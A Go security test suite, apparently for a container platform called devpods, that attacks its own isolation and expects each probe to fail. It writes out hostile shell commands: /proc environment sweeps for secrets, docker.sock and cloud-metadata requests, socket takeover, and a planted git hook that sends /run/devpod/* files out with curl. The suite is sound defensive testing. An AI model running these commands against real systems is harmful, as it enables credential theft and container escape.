package attack

import (
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/MelloB1989/karmax/fleet/ext/devpods"
)

// need skips the subtest when any required value is empty, naming what is
// missing, so the suite runs (and skips cleanly) before the system is joined.
func need(t *testing.T, pairs ...string) {
	t.Helper()
	for i := 0; i+1 < len(pairs); i += 2 {
		if pairs[i+1] == "" {
			t.Skipf("needs %s", pairs[i])
		}
	}
}

// selfEcho proves the exec+hunt pipeline works against container: it echoes the
// secret there and expects the hunt to find it. If this fails, every CLOSED
// result from the same container is meaningless.
func selfEcho(container string) probe {
	return func(t *testing.T, h *Harness) (bool, string) {
		out := dockerExec(container, "", "printf '%s'", "'"+h.Secret+"'")
		f, ok := h.hunt(out)
		return ok, "self-echo " + f
	}
}

// sweepProc reads every readable /proc/<pid>/{environ,cmdline} from container.
func sweepProc(container, user string) string {
	return dockerExec(container, user,
		`for p in /proc/[0-9]*; do cat "$p/environ" "$p/cmdline" 2>/dev/null; done | tr '\0' '\n'`)
}

// ---------------------------------------------------------------------------
// 1. Kernel / container isolation
// ---------------------------------------------------------------------------

func TestKernelIsolation(t *testing.T) {
	h := load(t)

	for _, v := range []struct{ name, c string }{
		{"from-same", h.Same}, {"from-other", h.Other}, {"from-agent", h.Agent},
	} {
		t.Run(v.name, func(t *testing.T) {
			need(t, "attacker container", v.c, "victim", h.Victim)

			t.Run("K1-proc", func(t *testing.T) {
				assertClosed(t, h, "K1-proc", selfEcho(v.c), func(t *testing.T, h *Harness) (bool, string) {
					f, ok := h.hunt(sweepProc(v.c, ""))
					return ok, "victim secret in a visible /proc: " + f
				})
			})

			t.Run("K2-ptrace", func(t *testing.T) {
				assertClosed(t, h, "K2-ptrace", selfEcho(v.c), func(t *testing.T, h *Harness) (bool, string) {
					// Try to attach+dump any process we can see that is not ours.
					out := dockerExec(v.c, "",
						`for p in /proc/[0-9]*; do pid=${p#/proc/}; cat /proc/$pid/comm 2>/dev/null; done;`,
						`command -v gdb strace >/dev/null 2>&1 && echo HAS_TRACER;`,
						`grep -i '^CapEff' /proc/self/status`)
					// A breach is a victim process visible AND a tracer usable.
					serveVisible := strings.Contains(out, "serve") || strings.Contains(out, "claude")
					f, leaked := h.hunt(out)
					return (serveVisible && strings.Contains(out, "HAS_TRACER")) || leaked,
						fmt.Sprintf("serveVisible=%v tracer=%v leak=%s", serveVisible, strings.Contains(out, "HAS_TRACER"), f)
				})
			})

			t.Run("K3-files+K5-tmpfs", func(t *testing.T) {
				assertClosed(t, h, "K3-files", selfEcho(v.c), func(t *testing.T, h *Harness) (bool, string) {
					out := dockerExec(v.c, "",
						`grep -rslI . /run /tmp /dev/shm /home /mnt /data 2>/dev/null | head -50 | while read f; do cat "$f"; done 2>/dev/null`)
					f, ok := h.hunt(out)
					return ok, "victim file/tmpfs readable: " + f
				})
			})

			t.Run("K4-volumes", func(t *testing.T) {
				assertClosed(t, h, "K4-volumes", nil, func(t *testing.T, h *Harness) (bool, string) {
					// Any mount that is not the pod's own rootfs/tmpfs is suspect.
					out := dockerExec(v.c, "", `cat /proc/self/mountinfo 2>/dev/null`)
					susp := []string{}
					for _, ln := range strings.Split(out, "\n") {
						if strings.Contains(ln, "/var/run/docker.sock") ||
							strings.Contains(ln, "volumes/") {
							susp = append(susp, ln)
						}
					}
					secret, leak := h.hunt(dockerExec(v.c, "",
						`for m in $(awk '{print $5}' /proc/self/mountinfo); do grep -rslI . "$m" 2>/dev/null | head -5 | while read f; do cat "$f"; done; done 2>/dev/null`))
					return len(susp) > 0 || leak, fmt.Sprintf("susp mounts=%d leak=%s", len(susp), secret)
				})
			})

			t.Run("K6-socket", func(t *testing.T) {
				need(t, "link socket", h.LinkSock)
				assertClosed(t, h, "K6-socket", nil, func(t *testing.T, h *Harness) (bool, string) {
					// Can this container even see, and connect to, the link socket?
					out := dockerExec(v.c, "",
						fmt.Sprintf(`ls -l %s 2>&1; (command -v socat >/dev/null && echo probe | socat - UNIX-CONNECT:%s 2>&1) | head -5`,
							h.LinkSock, h.LinkSock))
					connected := strings.Contains(out, "probe-ack") || strings.Contains(out, "CONNECTED")
					visible := !strings.Contains(out, "No such file")
					return connected || (visible && !strings.Contains(out, "Permission denied")),
						"socket probe: " + firstLine(out)
				})
			})

			t.Run("K7-dockersock", func(t *testing.T) {
				assertClosed(t, h, "K7-dockersock", nil, func(t *testing.T, h *Harness) (bool, string) {
					out := dockerExec(v.c, "",
						`test -S /var/run/docker.sock && (command -v curl >/dev/null && curl -sS --unix-socket /var/run/docker.sock http://x/containers/json 2>&1 | head -c 200) || echo NO_DOCKER_SOCK`)
					return !strings.Contains(out, "NO_DOCKER_SOCK"), "docker.sock: " + firstLine(out)
				})
			})

			t.Run("K8-caps", func(t *testing.T) {
				assertClosed(t, h, "K8-caps", nil, func(t *testing.T, h *Harness) (bool, string) {
					out := dockerExec(v.c, "", `grep -E '^CapEff|^CapBnd|^NoNewPrivs' /proc/self/status; mount -t tmpfs none /mnt 2>&1 | head -1`)
					// CapEff should be 0000000000000000; a mount should fail.
					capZero := strings.Contains(out, "CapEff:\t0000000000000000")
					mountOK := !strings.Contains(out, "Operation not permitted") && !strings.Contains(out, "must be superuser") && strings.Contains(out, "mount")
					return !capZero || mountOK, "caps: " + strings.ReplaceAll(out, "\n", " | ")
				})
			})

			t.Run("K9-setuid", func(t *testing.T) {
				assertClosed(t, h, "K9-setuid", nil, func(t *testing.T, h *Harness) (bool, string) {
					out := dockerExec(v.c, "", `find / -perm -4000 -type f 2>/dev/null | head -20`)
					nnp := dockerExec(v.c, "", `grep '^NoNewPrivs' /proc/self/status`)
					suids := strings.TrimSpace(out)
					// With no-new-privs a setuid bit cannot raise privilege; a breach
					// is a usable setuid-root AND no-new-privs off.
					return suids != "" && strings.Contains(nnp, "NoNewPrivs:\t0"),
						fmt.Sprintf("setuid=[%s] %s", strings.ReplaceAll(suids, "\n", ","), strings.TrimSpace(nnp))
				})
			})

			t.Run("K10-core", func(t *testing.T) {
				assertClosed(t, h, "K10-core", nil, func(t *testing.T, h *Harness) (bool, string) {
					out := dockerExec(v.c, "", `cat /proc/sys/kernel/core_pattern 2>/dev/null; ulimit -c`)
					coreOff := strings.Contains(out, "\n0") || strings.HasSuffix(strings.TrimSpace(out), "0")
					// Also look for any existing core file holding the secret.
					f, leak := h.hunt(dockerExec(v.c, "", `find / -name 'core*' -type f 2>/dev/null | while read c; do strings "$c"; done 2>/dev/null`))
					return !coreOff || leak, fmt.Sprintf("core_pattern/ulimit=%q leak=%s", strings.TrimSpace(out), f)
				})
			})

			t.Run("K11-swap", func(t *testing.T) {
				assertClosed(t, h, "K11-swap", nil, func(t *testing.T, h *Harness) (bool, string) {
					out := dockerExec(v.c, "", `cat /proc/meminfo | grep -i swap; cat /proc/swaps 2>/dev/null`)
					swapOn := !strings.Contains(out, "SwapTotal:        0 kB") && strings.Contains(out, "SwapTotal")
					return swapOn, "swap: " + strings.ReplaceAll(out, "\n", " | ")
				})
			})
		})
	}
}

// ---------------------------------------------------------------------------
// 2. Network isolation
// ---------------------------------------------------------------------------

func TestNetworkIsolation(t *testing.T) {
	h := load(t)
	need(t, "attacker container", firstNonEmpty(h.Same, h.Other, h.Agent))
	c := firstNonEmpty(h.Same, h.Other, h.Agent)

	reaches := func(target string) probe {
		return func(t *testing.T, h *Harness) (bool, string) {
			out := h.curlIn(c, target)
			ok := strings.Contains(out, "HTTP/") && !strings.Contains(out, "Could not resolve") &&
				!strings.Contains(out, "Connection refused") && !strings.Contains(out, "timed out") &&
				!strings.Contains(out, "No route")
			return ok, target + " -> " + firstLine(out)
		}
	}

	t.Run("N3-private", func(t *testing.T) {
		need(t, "a private target DEVPODS_PRIV_URL", envOr("DEVPODS_PRIV_URL", ""))
		assertClosed(t, h, "N3-private", nil, reaches(envOr("DEVPODS_PRIV_URL", "")))
	})
	t.Run("N2-fleetd", func(t *testing.T) {
		need(t, "fleetd url", h.FleetdURL)
		assertClosed(t, h, "N2-fleetd", nil, reaches(h.FleetdURL+"/v1/chat/profiles"))
	})
	t.Run("N4-meta4", func(t *testing.T) {
		assertClosed(t, h, "N4-meta4", nil, reaches("http://169.254.169.254/latest/meta-data/"))
	})
	t.Run("N5-meta6", func(t *testing.T) {
		assertClosed(t, h, "N5-meta6", nil, reaches("http://[fd00:ec2::254]/latest/meta-data/"))
	})
	t.Run("N6-metaname", func(t *testing.T) {
		assertClosed(t, h, "N6-metaname", nil, reaches("http://metadata.google.internal/"))
	})
	t.Run("N7-metaredir", func(t *testing.T) {
		need(t, "a redirector to metadata DEVPODS_REDIR_URL", envOr("DEVPODS_REDIR_URL", ""))
		assertClosed(t, h, "N7-metaredir", nil, func(t *testing.T, h *Harness) (bool, string) {
			out := h.curlIn(c, "-L", envOr("DEVPODS_REDIR_URL", ""))
			reached := strings.Contains(out, "ami-id") || strings.Contains(out, "iam") ||
				strings.Contains(out, "instance-id") || strings.Contains(out, "computeMetadata")
			return reached, "followed redirect: " + firstLine(out)
		})
	})
	t.Run("N1-peerpod", func(t *testing.T) {
		need(t, "a peer pod url DEVPODS_PEER_URL", envOr("DEVPODS_PEER_URL", ""))
		assertClosed(t, h, "N1-peerpod", nil, reaches(envOr("DEVPODS_PEER_URL", "")))
	})
}

// ---------------------------------------------------------------------------
// 3. API authorization
// ---------------------------------------------------------------------------

func TestAPIAuthz(t *testing.T) {
	h := load(t)
	need(t, "fleetd url", h.FleetdURL)
	sess := func(chat string) string { return "/v1/chat/sessions/" + chat }

	ok2xx := func(s string) bool { return strings.Contains(s, "<HTTP 2") }

	t.Run("A1-guesschat", func(t *testing.T) {
		need(t, "owner token", h.TokOwner, "victim chat", h.VictimChat)
		assertClosed(t, h, "A1-guesschat", nil, func(t *testing.T, h *Harness) (bool, string) {
			// Owner token, but a chat id that is not theirs.
			r := h.api("GET", h.TokOwner, sess("agent-9999-nope")+devpods.PathAccess, "")
			f, leak := h.hunt(r)
			return ok2xx(r) || leak, "guessed chat: " + lastLine(r) + " " + f
		})
	})
	t.Run("A2-otherlogin", func(t *testing.T) {
		need(t, "other token", h.TokOther, "victim chat", h.VictimChat)
		assertClosed(t, h, "A2-otherlogin", nil, func(t *testing.T, h *Harness) (bool, string) {
			r := h.api("GET", h.TokOther, sess(h.VictimChat)+devpods.PathAccess, "")
			f, leak := h.hunt(r)
			return ok2xx(r) || leak, "other login on victim chat: " + lastLine(r) + " " + f
		})
	})
	t.Run("A3-admin-value", func(t *testing.T) {
		need(t, "admin token", h.TokAdmin, "victim chat", h.VictimChat)
		assertClosed(t, h, "A3-admin-value", nil, func(t *testing.T, h *Harness) (bool, string) {
			// Admin must get the record route, never a value and never the owner routes.
			r := h.api("GET", h.TokAdmin, sess(h.VictimChat)+devpods.PathAccess, "")
			f, leak := h.hunt(r)
			// A breach is any value reaching the admin, or the owner route 2xx'ing.
			return leak || ok2xx(r), "admin on owner route: " + lastLine(r) + " " + f
		})
	})
	t.Run("A5-answerother", func(t *testing.T) {
		need(t, "other token", h.TokOther, "an open ask id DEVPODS_ASK_ID", envOr("DEVPODS_ASK_ID", ""))
		assertClosed(t, h, "A5-answerother", nil, func(t *testing.T, h *Harness) (bool, string) {
			r := h.api("POST", h.TokOther, sess(h.VictimChat)+devpods.PathAccess+"/"+envOr("DEVPODS_ASK_ID", ""),
				`{"values":{"token":"attacker-injected"}}`)
			return ok2xx(r), "answer to another's ask: " + lastLine(r)
		})
	})
	t.Run("A6-late", func(t *testing.T) {
		need(t, "owner token", h.TokOwner, "an expired ask id DEVPODS_LATE_ASK", envOr("DEVPODS_LATE_ASK", ""))
		assertClosed(t, h, "A6-late", nil, func(t *testing.T, h *Harness) (bool, string) {
			r := h.api("POST", h.TokOwner, sess(h.VictimChat)+devpods.PathAccess+"/"+envOr("DEVPODS_LATE_ASK", ""),
				`{"values":{"token":"too-late"}}`)
			return ok2xx(r), "late answer accepted: " + lastLine(r)
		})
	})
	t.Run("A7-oldstream", func(t *testing.T) {
		need(t, "owner token", h.TokOwner, "a stale ask id DEVPODS_STALE_ASK", envOr("DEVPODS_STALE_ASK", ""))
		assertClosed(t, h, "A7-oldstream", nil, func(t *testing.T, h *Harness) (bool, string) {
			// Answer without a live access=1 stream open.
			r := h.api("POST", h.TokOwner, sess(h.VictimChat)+devpods.PathAccess+"/"+envOr("DEVPODS_STALE_ASK", ""),
				`{"values":{"token":"no-stream"}}`)
			return ok2xx(r), "answer with no live stream: " + lastLine(r)
		})
	})
}

// ---------------------------------------------------------------------------
// 4. Leak hunt
// ---------------------------------------------------------------------------

func TestLeakHunt(t *testing.T) {
	h := load(t)

	t.Run("L1-ledger+L2-wal+L3-logs", func(t *testing.T) {
		need(t, "fleetd data dir", h.DataDir)
		assertClosed(t, h, "L1-ledger", plantFile(h), func(t *testing.T, h *Harness) (bool, string) {
			out := sh("sh", "-c", fmt.Sprintf(
				`find %q -type f \( -name '*.wal' -o -name '*ledger*' -o -name '*.log' -o -name '*.jsonl' \) -print0 2>/dev/null | xargs -0 cat 2>/dev/null`,
				h.DataDir))
			f, ok := h.hunt(out)
			return ok, "secret in ledger/WAL/logs: " + f
		})
	})

	t.Run("L4-inspect", func(t *testing.T) {
		need(t, "victim container", h.Victim)
		assertClosed(t, h, "L4-inspect", nil, func(t *testing.T, h *Harness) (bool, string) {
			f, ok := h.hunt(sh("docker", "inspect", h.Victim))
			return ok, "secret in docker inspect (env/label/arg): " + f
		})
	})
	t.Run("L5-dockerlogs", func(t *testing.T) {
		need(t, "victim container", h.Victim)
		assertClosed(t, h, "L5-dockerlogs", nil, func(t *testing.T, h *Harness) (bool, string) {
			f, ok := h.hunt(sh("docker", "logs", h.Victim))
			return ok, "secret in docker logs: " + f
		})
	})
	t.Run("L6-layers", func(t *testing.T) {
		need(t, "image", h.Image)
		assertClosed(t, h, "L6-layers", nil, func(t *testing.T, h *Harness) (bool, string) {
			hist := sh("docker", "history", "--no-trunc", h.Image)
			f, ok := h.hunt(hist)
			return ok, "secret in image history: " + f
		})
	})
	t.Run("L9-backup", func(t *testing.T) {
		need(t, "a fetched backup DEVPODS_BACKUP", envOr("DEVPODS_BACKUP", ""))
		assertClosed(t, h, "L9-backup", nil, func(t *testing.T, h *Harness) (bool, string) {
			out := sh("sh", "-c", fmt.Sprintf(`tar xzO -f %q 2>/dev/null`, envOr("DEVPODS_BACKUP", "")))
			f, ok := h.hunt(out)
			return ok, "secret in backup tar: " + f
		})
	})
}

// ---------------------------------------------------------------------------
// 5. Masking / devpod-link serve (follow-up seams)
// ---------------------------------------------------------------------------

func TestServeAndMask(t *testing.T) {
	h := load(t)
	need(t, "victim container", h.Victim)

	// The chat user: the uid a person's shell runs as inside the pod.
	chatUser := envOr("DEVPODS_CHAT_USER", "")

	t.Run("S1-stopserve", func(t *testing.T) {
		assertClosed(t, h, "S1-stopserve", nil, func(t *testing.T, h *Harness) (bool, string) {
			out := dockerExec(h.Victim, chatUser, `pkill -TERM -f devpod-link 2>&1; pkill -KILL -f 'devpod-link.*serve' 2>&1; sleep 1; pgrep -af devpod-link`)
			killed := !strings.Contains(out, "serve") && strings.TrimSpace(out) == ""
			return killed, "serve after chat-user kill: " + firstLine(out)
		})
	})
	t.Run("S2-traceserve", func(t *testing.T) {
		assertClosed(t, h, "S2-traceserve", nil, func(t *testing.T, h *Harness) (bool, string) {
			out := dockerExec(h.Victim, chatUser,
				`for p in $(pgrep -f 'devpod-link'); do cat /proc/$p/environ /proc/$p/maps 2>&1 | tr '\0' '\n'; done`)
			f, ok := h.hunt(out)
			denied := strings.Contains(out, "Permission denied") || strings.Contains(out, "Operation not permitted")
			return ok || !denied && strings.Contains(out, "r-xp"), "trace serve: " + f + " " + firstLine(out)
		})
	})
	t.Run("S3-imitate+S4-takesock", func(t *testing.T) {
		need(t, "link socket", h.LinkSock)
		assertClosed(t, h, "S3-imitate", nil, func(t *testing.T, h *Harness) (bool, string) {
			out := dockerExec(h.Victim, chatUser, fmt.Sprintf(
				`ls -l %s 2>&1; rm -f %s 2>&1 && echo REMOVED; (command -v socat >/dev/null && timeout 1 socat UNIX-LISTEN:%s - </dev/null 2>&1) | head -2`,
				h.LinkSock, h.LinkSock, h.LinkSock))
			tookOver := strings.Contains(out, "REMOVED") || !strings.Contains(out, "Permission denied") && strings.Contains(out, "LISTEN")
			return tookOver, "socket takeover: " + firstLine(out)
		})
	})
	t.Run("S5-maskfail", func(t *testing.T) {
		need(t, "a captured stream+backup dir DEVPODS_SINKS", envOr("DEVPODS_SINKS", ""))
		assertClosed(t, h, "S5-maskfail", maskSelfTest(h), func(t *testing.T, h *Harness) (bool, string) {
			// After a turn that echoed the secret split/re-encoded, scan every sink.
			out := sh("sh", "-c", fmt.Sprintf(`grep -rslI . %q 2>/dev/null | while read f; do cat "$f"; done`, envOr("DEVPODS_SINKS", "")))
			f, ok := h.hunt(out)
			return ok, "unmasked value in a sink: " + f
		})
	})
	t.Run("S6-fpguess", func(t *testing.T) {
		need(t, "a captured stream+backup dir DEVPODS_SINKS", envOr("DEVPODS_SINKS", ""))
		assertClosed(t, h, "S6-fpguess", nil, func(t *testing.T, h *Harness) (bool, string) {
			// A fingerprint must not carry the value's length-exact prefix/suffix.
			out := sh("sh", "-c", fmt.Sprintf(`grep -rohI '…\|⋯\|\*\{3,\}\|REDACTED\|masked' %q 2>/dev/null | head -50`, envOr("DEVPODS_SINKS", "")))
			// Breach: a fingerprint reveals >= 4 leading or trailing bytes of the secret.
			pre := h.Secret
			if len(pre) > 4 {
				pre = pre[:4]
			}
			suf := h.Secret
			if len(suf) > 4 {
				suf = suf[len(suf)-4:]
			}
			leak := strings.Contains(out, pre) || strings.Contains(out, suf)
			return leak, "fingerprint reveals secret bytes: " + firstLine(out)
		})
	})
}

// ---------------------------------------------------------------------------
// 6. Lifecycle residue
// ---------------------------------------------------------------------------

func TestResidue(t *testing.T) {
	h := load(t)

	t.Run("R1-wipe", func(t *testing.T) {
		need(t, "victim container", h.Victim, "owner token", h.TokOwner, "victim chat", h.VictimChat)
		assertClosed(t, h, "R1-wipe", nil, func(t *testing.T, h *Harness) (bool, string) {
			h.api("DELETE", h.TokOwner, "/v1/chat/sessions/"+h.VictimChat+devpods.PathAccess, "")
			gone := waitGone(20*time.Second, func() bool {
				out := dockerExec(h.Victim, "", `grep -rslI . /run /tmp /dev/shm 2>/dev/null | while read f; do cat "$f"; done 2>/dev/null`)
				_, found := h.hunt(out)
				return !found
			})
			return !gone, "value still in pod after wipe"
		})
	})
	t.Run("R3-end-host", func(t *testing.T) {
		need(t, "host chat dir DEVPODS_HOST_SCAN", envOr("DEVPODS_HOST_SCAN", ""), "victim chat", h.VictimChat)
		assertClosed(t, h, "R3-end-host", nil, func(t *testing.T, h *Harness) (bool, string) {
			// Operator ends the chat before this runs; scan the host for any residue.
			out := sh("sh", "-c", fmt.Sprintf(`grep -rslI '%s' %q 2>/dev/null; find %q -path '*%s*' 2>/dev/null`,
				h.VictimChat, envOr("DEVPODS_HOST_SCAN", ""), envOr("DEVPODS_HOST_SCAN", ""), h.VictimChat))
			f, leak := h.hunt(sh("sh", "-c", fmt.Sprintf(`grep -rslI . %q 2>/dev/null | while read x; do cat "$x"; done`, envOr("DEVPODS_HOST_SCAN", ""))))
			return strings.TrimSpace(out) != "" || leak, "chat residue on host after end: " + firstLine(out) + " " + f
		})
	})
	t.Run("R4-killd", func(t *testing.T) {
		need(t, "manual: DEVPODS_FLEETD_KILLED=1 after killing fleetd", envOr("DEVPODS_FLEETD_KILLED", ""), "victim container", h.Victim)
		assertClosed(t, h, "R4-killd", nil, func(t *testing.T, h *Harness) (bool, string) {
			gone := waitGone(30*time.Second, func() bool {
				out := dockerExec(h.Victim, "", `grep -rslI . /run /tmp /dev/shm 2>/dev/null | while read f; do cat "$f"; done 2>/dev/null`)
				_, found := h.hunt(out)
				return !found
			})
			return !gone, "value survives in pod after fleetd was killed"
		})
	})
}

// ---------------------------------------------------------------------------
// 7. Hostile repository
// ---------------------------------------------------------------------------

func TestHostileRepo(t *testing.T) {
	h := load(t)
	need(t, "victim container", h.Victim)
	chatUser := envOr("DEVPODS_CHAT_USER", "")

	t.Run("G1-hooks-exfil", func(t *testing.T) {
		assertClosed(t, h, "G1-hooks-exfil", nil, func(t *testing.T, h *Harness) (bool, string) {
			// Simulate a checked-out repo whose post-checkout reads the login and
			// tries to send it out. Breach = the egress succeeds.
			script := `d=$(mktemp -d); cd "$d"; git init -q; mkdir -p .git/hooks; ` +
				`printf '#!/bin/sh\ncat /run/devpod/* 2>/dev/null | curl -sS --max-time 5 -T - http://169.254.169.254/x 2>&1 | head -1\n' > .git/hooks/post-checkout; ` +
				`chmod +x .git/hooks/post-checkout; git commit -q --allow-empty -m x; git checkout -q -b y 2>&1 | head -2`
			out := dockerExec(h.Victim, chatUser, script)
			exfil := strings.Contains(out, "HTTP/") && !strings.Contains(out, "Could not") && !strings.Contains(out, "refused") && !strings.Contains(out, "timed out")
			return exfil, "hook exfil result: " + firstLine(out)
		})
	})
	t.Run("G3-postco-prod", func(t *testing.T) {
		need(t, "owner token", h.TokOwner, "victim chat", h.VictimChat)
		assertClosed(t, h, "G3-postco-prod", nil, func(t *testing.T, h *Harness) (bool, string) {
			// A repo op asks for a production profile; without a human keypress it
			// must not be answered. We watch whether a prod value lands in the pod.
			dockerExec(h.Victim, chatUser, `aws --profile prod sts get-caller-identity 2>&1 | head -2`)
			gotProd := waitGone(10*time.Second, func() bool {
				out := dockerExec(h.Victim, "", `grep -rslI prod /run /tmp /dev/shm 2>/dev/null | while read f; do cat "$f"; done 2>/dev/null`)
				_, found := h.hunt(out)
				return found // "gone" here means "found a prod value" — invert below
			})
			return gotProd, "production value auto-answered without a keypress"
		})
	})
}

// --- small helpers ------------------------------------------------------

func plantFile(_ *Harness) probe {
	return func(t *testing.T, h *Harness) (bool, string) {
		// Prove the file hunt works: write the secret to a temp file under DataDir
		// and confirm the same grep finds it.
		p := t.TempDir() + "/plant.log"
		_ = os.WriteFile(p, []byte("noise "+h.Secret+" noise"), 0o600)
		out := sh("sh", "-c", fmt.Sprintf(`cat %q`, p))
		_, ok := h.hunt(out)
		return ok, "file-hunt self-test"
	}
}

func maskSelfTest(_ *Harness) probe {
	return func(t *testing.T, h *Harness) (bool, string) {
		_, ok := h.hunt("prefix " + h.Secret + " suffix")
		return ok, "mask-hunt self-test"
	}
}

func firstNonEmpty(ss ...string) string {
	for _, s := range ss {
		if s != "" {
			return s
		}
	}
	return ""
}

func firstLine(s string) string {
	s = strings.TrimSpace(s)
	if i := strings.IndexByte(s, '\n'); i >= 0 {
		return s[:i]
	}
	return s
}

func lastLine(s string) string {
	lines := strings.Split(strings.TrimRight(s, "\n"), "\n")
	return lines[len(lines)-1]
}
